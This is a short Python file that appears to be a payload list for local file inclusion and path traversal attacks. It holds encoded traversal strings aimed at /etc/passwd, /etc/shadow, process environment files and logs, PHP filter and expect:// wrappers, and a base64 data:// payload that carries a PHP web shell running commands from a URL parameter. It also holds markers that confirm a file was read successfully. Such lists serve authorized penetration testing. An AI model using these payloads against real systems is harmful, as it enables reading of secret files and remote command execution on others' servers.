"""
Local File Inclusion / Path Traversal Payload Dataset
For authorized security testing only.
"""

# Path traversal sequences for Unix systems
TRAVERSAL = [
    "../../../../../../etc/passwd",
    "../../../../../../../etc/passwd",
    "....//....//....//....//etc/passwd",
    "..%252f..%252f..%252f..%252fetc/passwd",
    "..%c0%af..%c0%af..%c0%afetc/passwd",
    "%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "....\\\\....\\\\....\\\\etc/passwd",
    "/etc/passwd",
    "/etc/shadow",
    "/etc/hosts",
    "/proc/self/environ",
    "/proc/version",
    "/proc/self/cmdline",
    "../../../../../../var/log/apache2/access.log",
    "../../../../../../var/log/auth.log",
    # Windows paths
    "..\\\\..\\\\..\\\\..\\\\windows\\\\win.ini",
    "..\\\\..\\\\..\\\\..\\\\windows\\\\system32\\\\drivers\\\\etc\\\\hosts",
    "....\\\\....\\\\....\\\\windows\\\\win.ini",
    "C:\\\\windows\\\\win.ini",
    # Null byte bypass
    "../../../../../../etc/passwd%00",
    "../../../../../../etc/passwd%00.html",
    "../../../../../../etc/passwd%00.jpg",
    # Encoding variants
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%00/..%00/..%00/etc/passwd",
    "..%0d/..%0d/..%0d/etc/passwd",
]

# PHP wrapper payloads
PHP_WRAPPERS = [
    "php://filter/convert.base64-encode/resource=index",
    "php://filter/convert.base64-encode/resource=config",
    "php://filter/read=string.rot13/resource=index.php",
    "php://input",
    "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg==",
    "expect://id",
]

# Indicators that confirm successful file inclusion
INDICATORS = {
    "unix": [
        "root:x:", "daemon:x:", "bin:x:",
        "/bin/bash", "/bin/sh", "nobody:x:",
    ],
    "windows": [
        "[boot loader]", "[extensions]",
        "ECHO is", "[operating systems]",
    ],
    "php_base64": "PD9waHA",
}
